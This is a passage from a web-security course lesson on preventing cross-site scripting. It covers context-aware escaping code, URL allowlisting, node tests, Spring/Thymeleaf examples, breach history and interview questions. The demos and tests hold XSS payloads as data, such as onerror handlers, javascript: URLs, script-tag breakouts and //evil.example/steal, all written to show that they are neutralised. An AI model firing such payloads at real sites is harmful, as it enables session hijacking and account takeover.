<p>In <a href="/courses/web-security/learn?lessonSlug=sec-1-4-phong-thu">Lesson 1.4</a>, we introduced the core rule of output encoding: <strong>never encode blindly — encode for the exact HTML/JS/URL context where the data lands</strong>. A single <code>escapeHtml()</code> function protects HTML text and double-quoted attributes, yet it is <em>not</em> enough for <code>href</code> URLs or inline JSON inside <code>&lt;script&gt;</code> tags.</p>

<p>Let us check all five contexts and fix every vulnerability from Demo 1 in one runnable module (note: we use <code>import.meta.url</code> and <code>pathToFileURL(process.argv[1]).href</code> so the script prints its demo output when run directly, while also letting Demo 4 import its helper functions cleanly without side effects):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as 03-va-theo-ngu-canh.mjs and run: node 03-va-theo-ngu-canh.mjs</span>
import { pathToFileURL } from 'node:url';

<span class="tok-comment">// Context 1 &amp; 2: HTML body and quoted HTML attribute values</span>
export function escapeHtml(value) {
  return String(value ?? '')
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#39;');
}

<span class="tok-comment">// Context 3: URLs placed in href / src — HTML escaping alone CANNOT stop javascript:</span>
export function safeHref(rawUrl) {
  <span class="tok-comment">// Strip ASCII control characters and surrounding whitespace (e.g. "&#92;tJaVaScRiPt:...")</span>
  const cleaned = String(rawUrl ?? '').replace(/[&#92;u0000-&#92;u001F&#92;u007F]/g, '').trim();
  if (!cleaned) return '#';
  <span class="tok-comment">// Allow safe relative paths starting with a single "/" (reject "//evil.com" and "/&#92;evil.com" — browsers treat "&#92;" as "/")</span>
  if (/^&#92;/(?![&#92;/&#92;&#92;])/.test(cleaned)) {
    return cleaned;
  }
  try {
    const parsed = new URL(cleaned);
    if (parsed.protocol === 'http:' || parsed.protocol === 'https:') {
      return parsed.href;
    }
  } catch {
    <span class="tok-comment">// Malformed URL falls through to safe fallback</span>
  }
  return '#';
}

<span class="tok-comment">// Context 4: Inline JSON inside &lt;script&gt; — JSON.stringify does NOT escape "&lt;/script&gt;"!</span>
export function safeInlineJson(data) {
  return JSON.stringify(data)
    .replaceAll('&lt;', '&#92;&#92;u003c')
    .replaceAll('&gt;', '&#92;&#92;u003e')
    .replaceAll('&amp;', '&#92;&#92;u0026')
    .replaceAll('&#92;u2028', '&#92;&#92;u2028')
    .replaceAll('&#92;u2029', '&#92;&#92;u2029');
}

<span class="tok-comment">// Context 5: Safe DOM insertion (Node.js simulation of real browser fix: el.textContent = params.get('notice'))</span>
export function renderDomNoticeSafe(fullBrowserUrl) {
  const url = new URL(fullBrowserUrl);
  const hashParams = new URLSearchParams(url.hash.replace(/^#/, ''));
  const notice = hashParams.get('notice') ?? '';
  <span class="tok-comment">// Node has no DOM, so we return JSON modeling a browser Text node (in browser: el.textContent = notice)</span>
  return {
    nodeType: 'TEXT_NODE',
    textContent: notice,
    serializedHtml: &#96;&lt;div id="notice-banner"&gt;&#36;{escapeHtml(notice)}&lt;/div&gt;&#96;,
  };
}

export function renderCommentSafe(author, body) {
  return &#96;&lt;li&gt;&lt;b&gt;&#36;{escapeHtml(author)}:&lt;/b&gt; &#36;{escapeHtml(body)}&lt;/li&gt;&#96;;
}

export function renderSearchInputSafe(query) {
  <span class="tok-comment">// ALWAYS wrap attributes in double quotes + escapeHtml</span>
  return &#96;&lt;input name="q" value="&#36;{escapeHtml(query)}"&gt;&lt;p&gt;Search: &#36;{escapeHtml(query)}&lt;/p&gt;&#96;;
}

export function renderProfileLinkSafe(label, website) {
  const href = safeHref(website);
  return &#96;&lt;a href="&#36;{escapeHtml(href)}"&gt;&#36;{escapeHtml(label)}&lt;/a&gt;&#96;;
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  console.log('=== 1. Stored XSS payload neutralized in HTML body ===');
  console.log(renderCommentSafe('mallory', '&lt;img src=x onerror="fetch(&#92;'/api/admin/promote&#92;')"&gt;'));
  console.log(renderCommentSafe("O'Brien &amp; Co.", 'Room B301 &lt;OK&gt;'));

  console.log('&#92;n=== 2. Reflected XSS &amp; attribute breakout neutralized ===');
  console.log(renderSearchInputSafe('" autofocus onfocus="alert(1)'));

  console.log('&#92;n=== 3. URL protocol allowlist blocks javascript: and data: ===');
  for (const u of [
    'https://labflow.local/rooms/B301',
    '/rooms/B301',
    'javascript:alert(1)',
    '  &#92;tJaVaScRiPt:alert(document.domain)',
    'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;',
    '//evil.example/steal',
    '/&#92;&#92;evil.example',
  ]) {
    console.log(&#96;&#36;{JSON.stringify(u)} =&gt; &#36;{renderProfileLinkSafe('Website', u)}&#96;);
  }

  console.log('&#92;n=== 4. Inline JSON safely escapes &lt;/script&gt; breakout ===');
  const payload = { bio: '&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;' };
  console.log('[UNSAFE JSON.stringify] ', &#96;&lt;script&gt;window.__DATA__=&#36;{JSON.stringify(payload)}&lt;/script&gt;&#96;);
  console.log('[SAFE   safeInlineJson] ', &#96;&lt;script&gt;window.__DATA__=&#36;{safeInlineJson(payload)}&lt;/script&gt;&#96;);

  console.log('&#92;n=== 5. DOM XSS fixed with textContent semantics ===');
  const domUrl = 'http://127.0.0.1:18521/rooms/B301#notice=' + encodeURIComponent('&lt;img src=x onerror="exfil()"&gt;');
  console.log(JSON.stringify(renderDomNoticeSafe(domUrl)));
}</code></pre>

<div class="out">=== 1. Stored XSS payload neutralized in HTML body ===
&lt;li&gt;&lt;b&gt;mallory:&lt;/b&gt; &amp;lt;img src=x onerror=&amp;quot;fetch(&amp;#39;/api/admin/promote&amp;#39;)&amp;quot;&amp;gt;&lt;/li&gt;
&lt;li&gt;&lt;b&gt;O&amp;#39;Brien &amp;amp; Co.:&lt;/b&gt; Room B301 &amp;lt;OK&amp;gt;&lt;/li&gt;

=== 2. Reflected XSS &amp; attribute breakout neutralized ===
&lt;input name="q" value="&amp;quot; autofocus onfocus=&amp;quot;alert(1)"&gt;&lt;p&gt;Search: &amp;quot; autofocus onfocus=&amp;quot;alert(1)&lt;/p&gt;

=== 3. URL protocol allowlist blocks javascript: and data: ===
"https://labflow.local/rooms/B301" =&gt; &lt;a href=&quot;https://labflow.local/rooms/B301&quot;&gt;Website&lt;/a&gt;
"/rooms/B301" =&gt; &lt;a href=&quot;/rooms/B301&quot;&gt;Website&lt;/a&gt;
"javascript:alert(1)" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;
"  &#92;tJaVaScRiPt:alert(document.domain)" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;
"data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;
"//evil.example/steal" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;
"/&#92;&#92;evil.example" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;

=== 4. Inline JSON safely escapes &lt;/script&gt; breakout ===
[UNSAFE JSON.stringify]  &lt;script&gt;window.__DATA__={"bio":"&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;"}&lt;/script&gt;
[SAFE   safeInlineJson]  &lt;script&gt;window.__DATA__={"bio":"&#92;u003c/script&#92;u003e&#92;u003cscript&#92;u003ealert(1)&#92;u003c/script&#92;u003e"}&lt;/script&gt;

=== 5. DOM XSS fixed with textContent semantics ===
{"nodeType":"TEXT_NODE","textContent":"&lt;img src=x onerror=&#92;"exfil()&#92;"&gt;","serializedHtml":"&lt;div id=&#92;"notice-banner&#92;"&gt;&amp;lt;img src=x onerror=&amp;quot;exfil()&amp;quot;&amp;gt;&lt;/div&gt;"}</div>

<p>Two details worth calling out in Demo 3: first, <code>safeHref</code> rejects <code>/&#92;evil.example</code> as well as <code>//evil.example/steal</code> because browsers treat a backslash <code>&#92;</code> like <code>/</code> in <code>http(s)</code> URLs, silently turning <code>/&#92;evil.example</code> into the external link <code>//evil.example</code> (open redirect / phishing). Second, Context 5 returns a JSON object only because Node.js has no browser DOM — in real frontend code, the actual DOM XSS fix is simply swapping <code>el.innerHTML = params.get('notice')</code> for <code>el.textContent = params.get('notice')</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Three subtle places where <code>escapeHtml()</code> alone STILL lets XSS through.</strong> (1) <strong>Unquoted attributes:</strong> if you write <code>&lt;input value=&#36;{escapeHtml(q)}&gt;</code> without surrounding quotes, the payload <code>x autofocus onfocus=alert(1)</code> contains zero <code>&lt;</code>, <code>&gt;</code>, or <code>"</code> characters — it breaks out using a plain space! Always quote attributes. (2) <strong><code>href</code> / <code>src</code> URLs:</strong> <code>javascript:alert(1)</code> has no HTML metacharacters, so <code>escapeHtml()</code> leaves it untouched; you must allowlist <code>http:</code> / <code>https:</code> (or single-<code>/</code> relative paths that do not start with <code>//</code> or <code>/&#92;</code>). (3) <strong>JSON inside <code>&lt;script&gt;</code>:</strong> the browser's HTML parser scans for the literal text <code>&lt;/script&gt;</code> <em>before</em> the JS parser even starts, so raw <code>JSON.stringify()</code> lets <code>&lt;/script&gt;&lt;script&gt;...</code> break straight out of the JSON string.</p></div>

<p>In real production code, you rarely concatenate HTML strings by hand: React and Next.js escape JSX expressions automatically (see <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a> for React's auto-escaping and its escape hatches like <code>dangerouslySetInnerHTML</code> and <code>href="javascript:..."</code>), and when you genuinely need user-authored rich HTML or Markdown you must pass it through an AST-based sanitizer like DOMPurify (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>) backed by a Content Security Policy (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>).</p>

<h4>Demo 4: Automated regression tests with <code>node --test</code></h4>
<p>Every XSS fix should be locked down with automated unit tests so a future refactor cannot accidentally reintroduce raw concatenation or weaken the URL allowlist:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as 04-test-hoi-quy-xss.mjs and run: node --test 04-test-hoi-quy-xss.mjs</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import {
  escapeHtml,
  safeHref,
  safeInlineJson,
  renderCommentSafe,
  renderSearchInputSafe,
  renderDomNoticeSafe,
} from './03-va-theo-ngu-canh.mjs';

test('escapes stored XSS payloads in comment HTML body', () =&gt; {
  const html = renderCommentSafe('mallory', '&lt;img src=x onerror="alert(1)"&gt;');
  assert.ok(!html.includes('&lt;img'));
  assert.ok(html.includes('&amp;lt;img src=x onerror=&amp;quot;alert(1)&amp;quot;&amp;gt;'));
});

test('escapes reflected XSS and double-quote attribute breakouts', () =&gt; {
  const html = renderSearchInputSafe('" onfocus="alert(1)&gt;&lt;script&gt;x&lt;/script&gt;');
  assert.ok(!html.includes('&lt;script&gt;'));
  assert.ok(html.includes('value="&amp;quot; onfocus=&amp;quot;alert(1)&amp;gt;&amp;lt;script&amp;gt;x&amp;lt;/script&amp;gt;"'));
});

test('blocks javascript:, mixed-case, and data: URLs while allowing safe links', () =&gt; {
  assert.equal(safeHref('javascript:alert(1)'), '#');
  assert.equal(safeHref(' &#92;tJaVaScRiPt:alert(1)'), '#');
  assert.equal(safeHref('data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;'), '#');
  assert.equal(safeHref('https://labflow.local/rooms/B301'), 'https://labflow.local/rooms/B301');
  assert.equal(safeHref('/rooms/B301'), '/rooms/B301');
});

test('neutralizes &lt;/script&gt; breakout inside inline JSON script block', () =&gt; {
  const encoded = safeInlineJson({ name: '&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;' });
  assert.ok(!encoded.includes('&lt;/script&gt;'));
  assert.ok(encoded.includes('&#92;&#92;u003c/script&#92;&#92;u003e'));
  <span class="tok-comment">// Still valid JSON when parsed back</span>
  assert.equal(JSON.parse(encoded).name, '&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;');
});

test('renders DOM hash notice as pure text node without executable HTML', () =&gt; {
  const url = 'http://127.0.0.1:18521/rooms/B301#notice=' + encodeURIComponent('&lt;svg onload=alert(1)&gt;');
  const rendered = renderDomNoticeSafe(url);
  assert.equal(rendered.nodeType, 'TEXT_NODE');
  assert.ok(!rendered.serializedHtml.includes('&lt;svg'));
  assert.equal(escapeHtml("O'Brien"), 'O&amp;#39;Brien');
});</code></pre>

<div class="out">✔ escapes stored XSS payloads in comment HTML body (0.454416ms)
✔ escapes reflected XSS and double-quote attribute breakouts (0.078625ms)
✔ blocks javascript:, mixed-case, and data: URLs while allowing safe links (0.510875ms)
✔ neutralizes &lt;/script&gt; breakout inside inline JSON script block (0.118459ms)
✔ renders DOM hash notice as pure text node without executable HTML (0.132125ms)
ℹ tests 5
ℹ suites 0
ℹ pass 5
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 61.547083</div>

<h3>In Spring Boot / Java: Thymeleaf <code>th:text</code> vs <code>th:utext</code> and OWASP Java Encoder</h3>
<p>If you work on a Spring Boot backend (for example during an internship or enterprise Java project), the exact same context rules apply. Quick syntax note: <code>@Controller</code> marks a class that returns an HTML template name (like <code>"room"</code> rendered by Thymeleaf), <code>@GetMapping</code> maps an HTTP GET path, <code>@RequestParam</code> reads a query string parameter, and <code>Model</code> carries variables into the template. <em>(The snippet below is illustrative and not executed in this lesson; it follows the same context-aware escaping rules as Demo 3.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// Spring Boot controller (illustrative — same context rules as Demo 3)</span>
import java.net.URI;
import org.owasp.encoder.Encode;
import org.springframework.stereotype.Controller;
import org.springframework.ui.Model;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestParam;

@Controller
public class RoomViewController {

  @GetMapping("/rooms/search")
  public String searchRooms(@RequestParam(defaultValue = "") String q,
                            @RequestParam(defaultValue = "") String website,
                            Model model) {
    model.addAttribute("query", q);
    <span class="tok-comment">// Allowlist URL protocol on the server before passing to th:href</span>
    model.addAttribute("safeWebsite", allowHttpOrRelative(website));
    return "rooms-search"; <span class="tok-comment">// renders templates/rooms-search.html via Thymeleaf</span>
  }

  private String allowHttpOrRelative(String raw) {
    String cleaned = raw == null ? "" : raw.replaceAll("[&#92;&#92;u0000-&#92;&#92;u001F&#92;&#92;u007F]", "").trim();
    if (cleaned.startsWith("/") &amp;&amp; !cleaned.startsWith("//") &amp;&amp; !cleaned.startsWith("/&#92;&#92;")) return cleaned;
    try {
      String scheme = URI.create(cleaned).getScheme();
      if ("http".equalsIgnoreCase(scheme) || "https".equalsIgnoreCase(scheme)) return cleaned;
    } catch (IllegalArgumentException ignored) {}
    return "#";
  }

  <span class="tok-comment">// If you ever MUST build an HTML fragment in Java code, use OWASP Java Encoder:</span>
  public String buildManualBadge(String label) {
    return "&lt;span title=&#92;"" + Encode.forHtmlAttribute(label) + "&#92;"&gt;"
        + Encode.forHtml(label) + "&lt;/span&gt;";
  }
}

<span class="tok-comment">/* Inside templates/rooms-search.html (Thymeleaf):
 * SAFE:      &lt;p th:text="&#36;{query}"&gt;&lt;/p&gt;               (HTML-escaped automatically)
 * SAFE:      &lt;a th:href="&#36;{safeWebsite}"&gt;Website&lt;/a&gt; (protocol already allowlisted)
 * DANGEROUS: &lt;p th:utext="&#36;{query}"&gt;&lt;/p&gt;              (unescaped raw HTML -&gt; XSS!)
 * DANGEROUS: returning raw "&lt;p&gt;" + q + "&lt;/p&gt;" from a @RestController with text/html
 */</span></code></pre>

<p>In Thymeleaf, <code>th:text</code> auto-escapes HTML while <code>th:utext</code> ("unescaped text") outputs raw HTML — review every <code>th:utext</code> with the same suspicion you give <code>innerHTML</code> in JavaScript. In legacy JSP views (common in older Java courses), avoid bare <code>&#36;{param.q}</code> and use JSTL <code>&lt;c:out value="&#36;{param.q}" /&gt;</code> or <code>Encode.forHtml(...)</code>.</p>

<h3>The attacker's view: how XSS is discovered, real-world breaches, and a real student-project lesson</h3>

<h4>How attackers and security testers detect XSS</h4>
<ul>
  <li><strong>Step 1 — Inject a harmless canary string:</strong> in your own lab, type a unique probe such as <code>xssprobe7391"'&lt;&gt;</code> into an input field or URL parameter, then search for <code>xssprobe7391</code> in both <em>View Page Source</em> and DevTools <em>Elements</em>. Check <em>where</em> it landed (HTML body, quoted attribute, unquoted attribute, <code>href</code>, or inside <code>&lt;script&gt;</code>) and <em>which</em> characters came back unescaped.</li>
  <li><strong>Step 2 — Trace DOM Sources to Sinks:</strong> search the frontend codebase for <code>innerHTML</code>, <code>outerHTML</code>, <code>insertAdjacentHTML</code>, <code>document.write</code>, <code>dangerouslySetInnerHTML</code>, and check whether any of them consumes <code>location.hash</code>, <code>location.search</code>, <code>document.referrer</code>, or <code>postMessage</code> data.</li>
  <li><strong>Step 3 — Automated tooling:</strong> security engineers use <strong>Burp Suite</strong> (Proxy + Repeater) to inspect raw server responses before browser normalization, <strong>OWASP ZAP</strong> for dynamic scanning (DAST), and <strong>Semgrep / CodeQL / ESLint</strong> in CI for static analysis (SAST) to flag unsafe sinks automatically (you will run these scanners hands-on in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>).</li>
</ul>

<h4>Real-world XSS incidents (with verified history)</h4>
<ul>
  <li><strong>The Samy Worm on MySpace (October 2005):</strong> one of the most famous Stored XSS incidents in web history. MySpace allowed users to customize profile pages and attempted to block <code>&lt;script&gt;</code> tags with a blacklist filter. Researcher Samy Kamkar bypassed the filter using browser quirks around CSS attributes and split strings, planting a self-propagating Stored XSS payload on his profile. Every visitor who viewed an infected profile automatically added Samy as a friend and copied the payload onto their own profile — spreading to over one million accounts in roughly 20 hours and forcing MySpace temporarily offline. <strong>Lesson:</strong> blacklist filters always lose to browser parsing quirks; Stored XSS scales exponentially.</li>
  <li><strong>TweetDeck XSS Worm (June 2014):</strong> a researcher discovered that TweetDeck failed to properly escape certain heart-emoji sequences inside tweets, allowing an injected <code>&lt;script class="xss"&gt;</code> tag to execute inside other TweetDeck users' browsers. The proof-of-concept tweet automatically retweeted itself tens of thousands of times within minutes, forcing Twitter to temporarily take TweetDeck offline to patch the rendering bug. <strong>Lesson:</strong> even large engineering teams ship Stored XSS when custom text parsers (emoji/link/Markdown renderers) bypass standard auto-escaping.</li>
</ul>

<div class="note-ct"><strong>Real student-project incident (14/11/2026 — Presigned R2 upload active-content gap):</strong> while auditing a live student production app during an Object Storage lab (reproduced locally on MinIO; no exploitation observed in production), two presigned-upload routes (<code>POST /files/presign</code> and <code>presignAttachment</code>) were found signing whatever <code>Content-Type</code> the client claimed, bypassing the central <code>assertSafeUploadType</code> check. That allowed uploading active web files (HTML, SVG, or JavaScript) with their executable MIME types into a shared media bucket. Why is that a <strong>Stored XSS</strong> risk? When a browser opens an uploaded <code>.svg</code> or <code>.html</code> file served as <code>image/svg+xml</code> or <code>text/html</code>, it executes any <code>&lt;script&gt;</code> inside that file on the origin serving the bucket! The team fixed it by passing every presign path through <code>safePresignContentType()</code>, downgrading HTML/SVG/JS/XML (checked by both MIME type and extension) to <code>application/octet-stream</code> so browsers download instead of execute (covered in detail in <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>).</div>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">2.1 Three kinds of XSS (this lesson)</div><div class="lz-nsub">Understand Stored, Reflected, and DOM XSS, Session Riding impact, and context-aware output encoding.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">2.2 XSS in React and Next.js</div><div class="lz-nsub">See how JSX auto-escapes by default — and how <code>dangerouslySetInnerHTML</code> or <code>href</code> props reopen XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Lesson 2.2</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">2.3 Sanitising HTML and Markdown</div><div class="lz-nsub">Use DOMPurify and strict allowlists when users legitimately need rich formatting (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">2.4 Content Security Policy (CSP)</div><div class="lz-nsub">Add a browser-enforced safety net with nonces and report-only rollout (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Related defences across the course</div><div class="lz-nsub"><code>HttpOnly</code> sessions (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">4.2</a>), XSS vs. CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">5.1</a>), <code>nosniff</code> headers (<a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">5.4</a>), and safe file uploads (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">6.2</a>).</div></div></div>
</div>

<h3>How engineering teams do this at work</h3>
<ul>
  <li><strong>PR review red flags:</strong> reviewers immediately search diffs for <code>innerHTML</code>, <code>outerHTML</code>, <code>insertAdjacentHTML</code>, <code>document.write</code>, <code>dangerouslySetInnerHTML</code>, <code>th:utext</code>, <code>v-html</code>, unquoted HTML attributes, dynamic <code>href</code>/<code>src</code> without a protocol check, and raw <code>JSON.stringify</code> inside <code>&lt;script&gt;</code> tags.</li>
  <li><strong>Safe-by-default frameworks + CI guardrails:</strong> teams rely on auto-escaping UI frameworks (React/Next.js, Thymeleaf <code>th:text</code>) and enforce ESLint / Semgrep rules that fail CI whenever a forbidden sink appears without an explicit security review comment.</li>
  <li><strong>Defence-in-depth HTTP headers:</strong> APIs returning JSON always send <code>Content-Type: application/json; charset=utf-8</code> together with <code>X-Content-Type-Options: nosniff</code> so browsers never sniff JSON or uploaded files as HTML (<a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Lesson 5.4</a>), paired with <code>HttpOnly</code> session cookies (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>) and a strict Content Security Policy (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>).</li>
  <li><strong>Browser-enforced DOM sink control (Trusted Types):</strong> mature frontend teams also enable the CSP directive <code>require-trusted-types-for 'script'</code> (<strong>Trusted Types</strong>), making the browser itself reject raw strings assigned to dangerous DOM sinks like <code>innerHTML</code> unless they pass through an audited policy. We walk through configuring CSP and Trusted Types in <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>.</li>
</ul>

<h4>Root-cause fixes vs. "looks safe" fixes that are NOT enough</h4>
<table>
  <thead>
    <tr>
      <th>Approach</th>
      <th>Verdict</th>
      <th>Why it works — or why it fails</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Context-aware auto-escaping + <code>textContent</code> + URL protocol allowlist</strong></td>
      <td><strong>Root-cause fix</strong></td>
      <td>Matches the exact parser (HTML body, quoted attribute, URL scheme, inline JSON, or DOM Text node) so untrusted characters stay data.</td>
    </tr>
    <tr>
      <td><strong>AST-based HTML sanitizer (DOMPurify / <code>sanitize-html</code>)</strong></td>
      <td><strong>Root-cause fix (for rich HTML)</strong></td>
      <td>Parses HTML into a real DOM/AST tree and keeps only allowlisted safe tags/attributes (covered in <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>).</td>
    </tr>
    <tr>
      <td><strong>CSP + Trusted Types (<code>require-trusted-types-for 'script'</code>)</strong></td>
      <td><strong>Browser-enforced guardrail</strong></td>
      <td>Forces the browser to block raw strings at DOM sinks such as <code>innerHTML</code> unless created by an approved policy, and limits script execution if a bug slips through (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>).</td>
    </tr>
    <tr>
      <td><strong>Regex blacklist stripping <code>&lt;script&gt;</code> or <code>onerror</code></strong></td>
      <td><strong>Not enough</strong></td>
      <td>Easily bypassed with <code>&lt;img src=x onerror=...&gt;</code>, <code>&lt;svg/onload=...&gt;</code>, nested tags (<code>&lt;scr&lt;script&gt;ipt&gt;</code>), mixed case, or HTML entities inside attributes.</td>
    </tr>
    <tr>
      <td><strong>Setting <code>HttpOnly</code> on cookies only</strong></td>
      <td><strong>Defence layer only</strong></td>
      <td>Stops JS from reading <code>document.cookie</code>, but does NOT stop Session Riding (calling APIs with the victim's session), reading DOM CSRF tokens, or fake login phishing.</td>
    </tr>
    <tr>
      <td><strong>Using <code>escapeHtml()</code> everywhere without checking context</strong></td>
      <td><strong>Not enough</strong></td>
      <td>Fails on <code>href="javascript:alert(1)"</code> (no HTML brackets), unquoted attributes (broken by spaces), and <code>&lt;/script&gt;</code> inside raw JSON script blocks.</td>
    </tr>
    <tr>
      <td><strong>HTML-encoding input before saving to the database</strong></td>
      <td><strong>Anti-pattern</strong></td>
      <td>Corrupts data for mobile apps, emails, and CSV exports (<code>O&amp;#39;Brien</code>), and still fails when output lands in a URL or JS context. Always encode at <em>output</em> time.</td>
    </tr>
  </tbody>
</table>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>"Explain the difference between Stored, Reflected, and DOM-based XSS. Why can DOM XSS completely bypass server logs and a WAF?"</strong><br>
  <em>Short answer:</em> Stored XSS persists the payload in storage (DB/files) and hits every viewer; Reflected XSS echoes a payload from a single request straight into the server's HTML response; DOM-based XSS happens entirely in client-side JS copying a Source (like <code>location.hash</code>) into a dangerous Sink (like <code>innerHTML</code>). Because browsers never transmit the <code>#fragment</code> to the server, neither server logs nor a network WAF ever sees a hash-based DOM XSS payload.</li>
  <li><strong>"If our session cookies have <code>HttpOnly</code> enabled, is XSS still critical?"</strong><br>
  <em>Short answer:</em> Yes. <code>HttpOnly</code> prevents JavaScript from reading the cookie string via <code>document.cookie</code>, which makes exfiltrating the raw cookie harder, but XSS inside the origin can still perform <strong>Session Riding</strong> — calling authenticated APIs via <code>fetch()</code> while the browser automatically attaches the <code>HttpOnly</code> cookie, reading CSRF tokens directly from the DOM, capturing passwords with a fake modal, or taking over admin actions.</li>
  <li><strong>"How is XSS different from CSRF, and how do they interact?"</strong><br>
  <em>Short answer:</em> XSS exploits the <strong>user's browser trusting a website</strong> (running attacker JS inside the victim site's origin with full read/write access to the DOM and responses). CSRF exploits the <strong>server trusting a user's browser</strong> (tricking the browser into sending a blind cross-site request with cookies attached, without reading the response — see <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>). If an app has XSS, the attacker can read any CSRF token from the page and completely defeat CSRF protection.</li>
  <li><strong>"What are Blind Stored XSS and Mutation XSS (mXSS)?"</strong><br>
  <em>Short answer:</em> <strong>Blind Stored XSS</strong> is Stored XSS whose payload executes in a separate interface the attacker cannot directly view (such as an internal admin moderation queue or support portal). <strong>Mutation XSS (mXSS)</strong> occurs when a payload looks harmless to an HTML filter or regex, but when inserted into <code>innerHTML</code> the browser's lenient HTML parser "repairs" and mutates the markup into an executable tag/event handler — which is why rich-HTML sanitization must rely on well-maintained, browser-aware libraries like DOMPurify (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>).</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li>Create a local folder <code>xss-lab</code> on your machine, copy <code>01-ba-loai-xss-lo-hong.mjs</code> and <code>02-hau-qua-that-session-riding.mjs</code>, and run both with <code>node</code>. In <code>01-ba-loai-xss-lo-hong.mjs</code>, add a fourth test case where a reflected search query uses <code>&lt;details open ontoggle="pwn()"&gt;</code> and confirm <code>detectExecutableMarkup</code> catches the <code>ontoggle</code> handler.</li>
  <li>Copy <code>03-va-theo-ngu-canh.mjs</code> and <code>04-test-hoi-quy-xss.mjs</code> into <code>xss-lab</code> and run <code>node --test 04-test-hoi-quy-xss.mjs</code> to see all 5 baseline tests pass.</li>
  <li>In <code>04-test-hoi-quy-xss.mjs</code>, add a 6th test that verifies <code>safeHref('vbscript:msgbox(1)')</code> returns <code>'#'</code>, <code>safeHref('//evil.example/phish')</code> returns <code>'#'</code>, <code>safeHref('/&#92;&#92;evil.example')</code> returns <code>'#'</code>, and <code>renderProfileLinkSafe('Click "me"', 'https://labflow.local/rooms/B301')</code> escapes the double quotes in the link label into <code>&amp;quot;</code>.</li>
  <li>Re-run <code>node --test 04-test-hoi-quy-xss.mjs</code> and verify every test passes with zero failures.</li>
</ol>
<p><strong>Done when:</strong> <code>node --test 04-test-hoi-quy-xss.mjs</code> prints <code>tests 6</code>, <code>pass 6</code>, <code>fail 0</code>, and you can explain in one sentence why <code>safeHref</code> blocks both <code>//evil.example/phish</code> and <code>/&#92;evil.example</code> while allowing <code>/rooms/B301</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Cross-Site Scripting (XSS, CWE-79)</span><span class="v">An injection flaw where untrusted data is interpreted as executable HTML or JavaScript inside another user's browser within the application's origin.</span></div>
  <div class="kv"><span class="k">Same-Origin Policy (SOP)</span><span class="v">Core browser isolation rule restricting scripts from one origin (scheme + host + port) from reading DOM or authenticated responses of another origin.</span></div>
  <div class="kv"><span class="k">Stored XSS (Persistent XSS)</span><span class="v">XSS whose payload is saved on the server (database, file, log) and runs automatically for every user who later views that content.</span></div>
  <div class="kv"><span class="k">Reflected XSS</span><span class="v">XSS whose payload is sent in a single request (URL query or form) and echoed unescaped into that immediate HTML response.</span></div>
  <div class="kv"><span class="k">DOM-based XSS (Source &amp; Sink)</span><span class="v">XSS triggered purely in browser JavaScript when data from an untrusted Source (like <code>location.hash</code>) flows into an unsafe Sink (like <code>innerHTML</code>).</span></div>
